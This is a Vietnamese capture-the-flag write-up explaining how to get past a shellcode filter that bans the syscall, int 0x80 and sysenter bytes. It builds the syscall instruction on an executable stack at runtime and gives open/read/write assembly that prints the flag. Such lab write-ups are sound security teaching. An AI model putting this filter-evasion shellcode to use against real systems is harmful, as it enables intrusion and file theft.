# Phân tích code

<img width="956" height="697" alt="Screenshot 2026-12-14 141424" src="https://github.com/user-attachments/assets/dde1413e-1fef-488e-a74c-e49ed9f5aceb" />

- Bài này cho phép mình nhập shellcode và thực thi. Tuy nhiên trước khi thực thi, chương trình sẽ dùng vòng lặp để kiểm tra xem có xuất hiện các byte cấm không gồm có syscall(x64), int 0x80(x86-64), sysenter.
- Thế nên mình cần tìm cách để dùng được syscall

<img width="457" height="95" alt="Screenshot 2026-12-14 151250" src="https://github.com/user-attachments/assets/ca5bf34d-cbd7-40ca-9df5-7333804a0ab4" />

- Để ý thì có lệnh `close(fd: 0)`: đóng file descriptor 0 (stdin), tức chương trình sẽ không đọc dữ liệu từ luồng nhập stdin. Nên nếu như dùng execve syscall thì dù có tạo được shell thì mình cũng không thể tương tác được.
- Vậy mình sẽ thử dùng `open`, `read`, `write` để in ra flag
 # Lớp bảo vệ
 <img width="892" height="301" alt="Screenshot 2026-12-14 143529" src="https://github.com/user-attachments/assets/5243d52c-1c07-499b-9146-31a2f5c84a74" />

# Ý tưởng
- Mình cần biến đổi hoặc tách chuỗi byte 0x050F (syscall) thành 1 chuỗi byte khác. Ý tưởng ban đầu là mình sẽ tìm 1 thanh ghi ổn định để đưa 0x050F-1 vào, rồi add giá trị đó lên thêm 1.
- Ví dụ
```
mov r9, 0x50f-1
add r9, 1
call r9
```
- NHƯNG khi dùng call để gọi 1 thanh ghi thì nó sẽ nhảy vào địa chỉ mà thanh ghi đang chứa rồi thực thi giá trị tại địa chỉ đó. Mà mình lại đưa thẳng giá trị 0x50f vào, lúc này khi call r9, chương trình sẽ nhảy vào địa chỉ 0x50f thay vì thực thi nó.
- **->**Mình cần cho r9 chứa địa chỉ mà địa chỉ đó chứa chuỗi 0x50f. Mình nhận ra mình có thể lấy được địa chỉ Stack, mặc dù địa chỉ Stack random nhưng có rsp là 1 điểm mốc, và thậm chí NX tắt nên khi nhảy đến địac hỉ Stack đó vẫn có thể thực thi  0x50f

# Khai thác
<img width="1591" height="393" alt="Screenshot 2026-12-14 151008" src="https://github.com/user-attachments/assets/878cbba9-41cb-4448-b384-6c5d95415d4c" />

- Mình sẽ chọn vị trí [rsp-0x60] để chứa chuỗi byte syscall
```
mov DWORD PTR [rsp-0x60], 0x050f-1               //đưa giá trị 0x050f-1 vào địa chỉ [rsp-0x60]
add DWORD PTR [rsp-0x60], 1               //tăng giá trị đó lên 1 để thành đúng giá trị byte syscall
lea r9, [rsp-0x60]               //đọc giá trị tại rsp-0x60 đưa vào r9
```
<img width="861" height="182" alt="Screenshot 2026-12-14 152704" src="https://github.com/user-attachments/assets/ee7153b1-018f-4edd-bc75-131fdca2b8a8" />
- Giờ mình sẽ đưa chuỗi flag lên

```
mov rdi, 0               
push rdi               //đưa null byte lên Stack rồi mới đưa flag lên
mov rdi, 8392585648256674918               
push rdi               //flag nằm trên null byte, khi đọc thì sẽ đọc từ từ đầu flag và gặp null byte để dừng đọc
```
- Open

```
mov rax, 2               //open
mov rdi, rsp               //trỏ tới đầu stack, nơi chứa flag
mov rsi, 0               
mov rdx, 0               
call r9               
```
- Read

```
mov rdi, rax               //đưa file descriptor vào rdi
mov rax, 0                     //read
mov rsi, rsp                //nơi dữ liệu được ghi vào
mov rdx, 100              //số byte ghi
call r9

```

- Write
```
mov rdi, 1                //stdout
mov rax, 1                //write
mov rsi, rsp                  //in từ vị trí đầu stack nơi chứa flag
mov rdx, 100                //số byte ghi
call r9
```


- Shell code đã hoàn thành, mình chạy thử thì nó lại không in ra flag cho mình. Nên mình cần phải vào GDB để xem.
<img width="952" height="1013" alt="Screenshot 2026-12-14 162853" src="https://github.com/user-attachments/assets/8664a69e-b21d-4457-975b-b2ad166bdd58" />

- Chương trình gặp lỗi SIGSEGV, do mình read 100 byte từ Stack, mà flag chưa tới 100 byte nên các byte còn lại là null, nên có thể nó đã ghi null byte vào saved-rip và dẫn đến lỗi, mình cần chương trình quay lại shellcode thể chạy tiếp.

<img width="307" height="118" alt="Screenshot 2026-12-14 164937" src="https://github.com/user-attachments/assets/fc3dac7d-be00-44fc-a6d1-a59668a49fcc" />

- Byte c3 là lệnh ret, nó sẽ lấy giá trị địa chỉ lệnh phía dưới và nhảy đến để thực thi. Vậy nếu mình đưa vào chuỗi 0xc3050f vào và thực thi thì sau khi syscall, nó vẫn sẽ lấy được lệnh tiếp

### Final Script

<img width="440" height="873" alt="Screenshot 2026-12-14 172651" src="https://github.com/user-attachments/assets/7e1f7bec-3166-42ad-9ddf-b373adcd8c3b" />


